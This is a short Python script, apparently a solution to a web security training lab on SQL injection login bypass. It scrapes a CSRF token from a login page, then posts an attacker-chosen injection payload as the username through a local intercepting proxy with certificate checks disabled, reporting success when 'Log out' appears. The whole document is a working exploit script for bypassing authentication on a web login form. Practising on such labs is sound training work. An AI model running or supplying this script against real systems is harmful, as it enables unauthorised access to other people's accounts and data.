# Lab: SQL injection vulnerability allowing login bypass

import requests
from bs4 import BeautifulSoup
import sys
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {"http": "127.0.0.1:8080", "https": "127.0.0.1:8080"}

def get_csrf_token(s: requests.Session, url: str):
    r = s.get(url, proxies=proxies, verify=False)

    soup = BeautifulSoup(r.text, "html.parser")
    csrf_input = soup.find("input", {"name": "csrf"})

    if csrf_input is None:
        raise ValueError("CSRF token not found")

    csrf = csrf_input.get("value") if csrf_input is not None else None

    if not csrf:
        raise ValueError("CSRF token not found")
    
    return csrf

def sqli(s: requests.Session, url: str, payload: str):
    try:
        csrf = get_csrf_token(s, url)
    except ValueError as e:
        print(f"[-] {e}")
        return False

    data = {
        "csrf": csrf,
        "username": payload,
        "password": "123"
    }
    r = s.post(url, data=data, proxies=proxies, verify=False)
    
    return "Log out" in r.text

def main():
    try:
        url = sys.argv[1]
        payload = sys.argv[2]
    except IndexError:
        print("[-] Usage: <url> <payload>")
        print('[-] Example: www.example.com "1=1"')
        return

    session = requests.Session()

    result = sqli(session, url, payload)
    if result:
        print("[+] SQLi successful!")
    else:
        print("[-] SQLi failed!")
    

if __name__ == "__main__":
    main()